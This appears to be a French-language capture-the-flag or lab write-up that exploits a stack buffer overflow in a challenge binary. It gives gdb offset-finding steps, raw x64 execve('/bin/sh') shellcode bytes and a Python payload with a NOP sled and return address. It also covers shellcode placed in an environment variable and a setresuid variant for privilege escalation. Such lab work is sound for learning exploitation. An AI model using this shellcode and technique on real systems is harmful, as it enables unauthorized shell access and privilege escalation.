Lorsqu'on regarde notre programme a exploiter, on voit que le systeme et la compilation laisse quasi toute les exploitation faisaible. 
Nous allons prendre 'la plus facile', un buffer overflow basique. Le but va etre de passer un shellcode contenant 'execve('bin/sh')' pour l'executer sur la stack.

La première chose est de trouver l'offset. On utilise gdb-peda, qui nous permet de creer puis d'avoir l'offset. 
Pour obtenir l'offset : 
- On creer un pattern dans un fichier (pattern create 200 <nom du fichier>)
- On lancer notre programme avec le pattern (r < <nom du fichier>)
- Quand il a crash, soit $rip possède une valeur qui n'est pas le ret de la fonction ou le programme a crash (exemple : RIP: 0x401630 (<auth_loop+292>: ret)) et du coup on prend la valeur dans RIP, sinon on regarde la valeur tout au dessus de la pile avec x/gx $rsp
- On copie la valeur et on la colle dans pattern offset

Une fois fait, on va commencer a faire notre exploit. On va prendre ce shellcode fait pour du x64 (il fait 23 octet) : 
\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05

L'exploit devrait ressembler a ca :
```python
import sys
sys.stdout.buffer.write(b'\x90' * <une partie de loffset> + b'<notre shellcode' + b'A' * <la fin de loffset> + b'<une addresse dans les nops de loffset>')```
La taille de l offset dans l exploit avec le shellcode va du coup etre offset - taille du shellcode (88 - 23 = 65)
Il nous manque une addresse ou taper dans les nops.
Pour l avoir on va aller regarder dans gdb ou sont les nops.
On lance notre exploit et quand il crash on lance : x/200xb $rsp-200
les nops vont de 0x7fffffffe210 a 0x7fffffffe242
On va taper sur 0x7fffffffe220 pour etre safe. 
On va besoin de rendre l'adresse en little endian pour le passer dans l'exploit 
On a donc \x20\xe2\xff\xff\xff\x7f

On a donc au final: 
import sys
sys.stdout.buffer.write(b'\x90' * 50 + b'\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x99\x0f\x05' + b'\x90' * 15 + b'\x20\xe2\xff\xff\xff\x7f')

Afficher quelque chose avec un shellcode : 
"\x48\x31\xc0\x48\xff\xc0\x48\x89\xc7\x48\x31\xd2\x48\xb8\x48\x45\x4c\x4c\x4f\x21\x0a\x00\x50\x48\x89\xe6\xb2\x07\x0f\x05\x48\x31\xc0\xb0\x3c\x48\x31\xff\x0f\x05"

Bon on est un peu bloqué en mettant le shellcode dans l'input visiblement. Je vais essayer de le mettre dans les variables d'environnement et de mettre l'adresse de la variable d'environnmenent dans l'input.

Avoir le shellcode dans une variable d'environnment marche ! 
Voici comment j'ai fais : 
- J'ai un executable c qui me permet de set la variable d'environnement (voir shellcode_in_env.c) et un executable qui me permet d'avoir l'adresse
J'execute le premier puis le deuxieme et je prends l'adresse qui s'affiche : 7fffffffe44c ici.

L'input sera du coup beaucoup plus simple : <NOPS * offset> <adresse shellcode>
Lorsque le ret de auth_loop va etre executer, rip va etre ecrasé par le rip saved, qui sera notre adresse. 
Faire ca nous permet d'avoir un shell ouvert. Par contre on a pas le bon utilisateur. Ce qui nous bloque pour voir le fichier .pass
J'ai essayer avec un shellcode qui setuid(0) ne marche pas non plus
Il va falloir mettre les mains dans la creation de shellcode.

addresse ret auth_loop : 0x0000000000401630

zappé tout les nop : 
(gdb) while *(unsigned char *) $pc == 0x90
 > si
 > end

 Le setuid ne marche pas. Dans gdb il échoue et en dehors on a toujours level00 en tant qu'utilisateur. 
 Il est d'autre fonction pour set l'uid qui le font sur d'autre uid que le principal. C'est la prochaine piste. 

 Voir les valeurs dans shellcode (le binaire) :
 objdump -D -b binary -m i386:x86-64 shellcode

La solution était bien d'avoir un shellcode personnalisé. Utilisé juste le call de setuid ne fonctionnait pas. Par contre, utiliser setresuid fonctionne. C'est surement liée a la facon dont le programme a été compilé.
Le reste du shellcode fait juste un execve(bin/sh).

Pour résumer il faut : 
- Créer un shellcode pour faire un setresuid a 1017 (id de flag00)
- Utiliser l'executable de shellcode_in_env pour mettre notre shellcode custom dans les variable d'env
- Récuperer l'adresse de notre variable d'env avec l'executable de getenv
- Avoir notre input avec exploit.py qui contient des nops * offset puis l'adresse de notre variable d'env
- Lancer (cat <fichier créer avec exploit.py>; cat) | ./case